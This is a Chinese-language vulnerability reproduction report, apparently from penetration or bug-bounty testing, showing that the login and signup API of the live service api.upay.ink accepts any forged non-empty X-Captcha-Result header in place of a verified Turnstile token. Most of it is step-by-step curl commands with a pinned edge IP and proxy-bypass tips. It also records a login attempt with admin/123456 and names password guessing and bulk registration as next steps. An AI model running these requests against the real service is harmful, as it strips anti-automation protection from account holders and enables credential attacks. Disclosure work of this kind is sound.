# api.upay.ink 登录/注册接口 Turnstile 服务端未校验（X-Captcha-Result 头存在性即放行）

## 一句话
`POST /v1/api/open/auth/login`（及 `/signup`）的人机校验只判断 `X-Captcha-Result` 头**是否存在且非空**，
从不向 Cloudflare Turnstile `siteverify` 校验票据真伪 —— 任意随机字符串即可越过验证码进入口令比对。

## 前置条件
- 能访问 `https://api.upay.ink`，零账号 / 零 Cookie / 零 Token。
- **必须直连**（`curl --noproxy '*'`）。经平台代理/中间人时 TLS 或响应被改写，会得到 000 或挑战页的假阴性。
- 域名解析不稳时用 CloudFront 边缘固定选路：`--resolve api.upay.ink:443:18.245.86.43`（不改 DNS）。

## 复现步骤

### 步骤 1 — 基线：不带验证码头，应停在验证码闸门
```bash
T=https://api.upay.ink ; J='Content-Type: application/json'
curl -sk --noproxy '*' -D - "$T/v1/api/open/auth/login" -H "$J" \
  -d '{"name":"probeuser","password":"123456"}'
```
期望：`200 / 113B`
```json
{"code":"10005","message":"Request forbidden","data":null}
```
（响应头 `x-result-code: 10005`）

### 步骤 2 — 主判据：只加一个任意伪造头 → 进入真实口令比对
```bash
curl -sk --noproxy '*' -D - "$T/v1/api/open/auth/login" -H "$J" \
  -H 'X-Captcha-Result: r4-1789fakevalue' \
  -d '{"name":"probeuser","password":"123456"}'
```
期望：`200 / 115B`
```json
{"code":"20010","message":"Invalid credentials","data":null}
```
（响应头 `x-result-code: 20010`；`20010` = 凭据无效，说明已越过验证码层做真实口令判定）

### 步骤 3 — 阴性对照：空值头仍被拦（证明判据是「非空」而非「存在」）
```bash
curl -sk --noproxy '*' -D - "$T/v1/api/open/auth/login" -H "$J" \
  -H 'X-Captcha-Result;' \
  -d '{"name":"probeuser","password":"123456"}'
```
`curl` 的 `X-Captcha-Result;` 语义 = 发送一个值为空的该头。期望仍为 `200 / 113B {"code":"10005",...}`。
→ 结合步骤 1/2：服务端逻辑等价于 `if (header exists && !empty) pass;`，填一个字符即可。

### 步骤 4 — 注册接口同缺陷（同一中间件，按路由挂载）
```bash
curl -sk --noproxy '*' "$T/v1/api/open/auth/signup" -H "$J" \
  -H 'X-Captcha-Result: ok-3' \
  -d '{"email":"probe@example.invalid","password":"123456","rePassword":"123456","smsCode":"000000","type":"register"}'
```
不带该头 → `10005`；带任意伪造头 → 跳过字段级校验直接进凭据/业务判定（`20010`）。

### 步骤 5 — 对照：找回密码接口根本不挂该中间件
```bash
curl -sk --noproxy '*' "$T/v1/api/open/auth/forget" -H "$J" \
  -d '{"email":"probe@example.invalid","type":"forget"}'
```
期望 `10000`：`SmsCode must be at least 6 characters in length` —— 不带任何验证码头也直达业务校验。

## 判定标准（三条全中才算成立）
| 观测 | 现象 | 含义 |
|---|---|---|
| 无 `X-Captcha-Result` 头 | `10005 Request forbidden` | 验证码闸门存在 |
| 任意非空伪造值 | `20010 Invalid credentials` | 闸门可被伪造穿透，Turnstile 无服务端校验 |
| 空值头 `X-Captcha-Result;` | `10005` | 判据为「存在且非空」，与票据内容无关 |

## 稳定性 / 复现记录
- 4 次独立随机值（`r4-1789fakevalue`、`bogus_1/2/3`）→ 全部 `20010`；
- 3 次不带头对照 → 全部 `10005`；
- 阴性对照标记串在响应体/响应头无回显，排除反射型误判；
- 同窗口 `GET /v1/api/open/systemconfig/list` 匿名 `200 {"code":"1",...}`，排除全站异常。

## 常见失败原因
1. 走了 mitm 代理 → 一律 `000` 或挑战页；加 `--noproxy '*'`。
2. 只看 `20010` 就下结论 → 必须先跑无头基线，否则可能本就无验证码。
3. 把 `10005` 误读为 WAF 拦截而放弃 —— 它是应用层返回，带 JSON body 与 `x-result-code` 头。
4. `isAdmin:true` 不影响该层（仍 `10005`），它不是绕过点。
5. 只发一次不做重复，无法排除偶发。

## 影响与延伸
登录面（商户/代理/管理员）与注册面失去反自动化防护，可对账号做在线口令校验 / 批量注册探测。
**未验证**：是否存在登录频控、失败锁定、IP 封禁；也未做字典爆破（仅 1 次默认口令 admin/123456 → 20010 未命中）。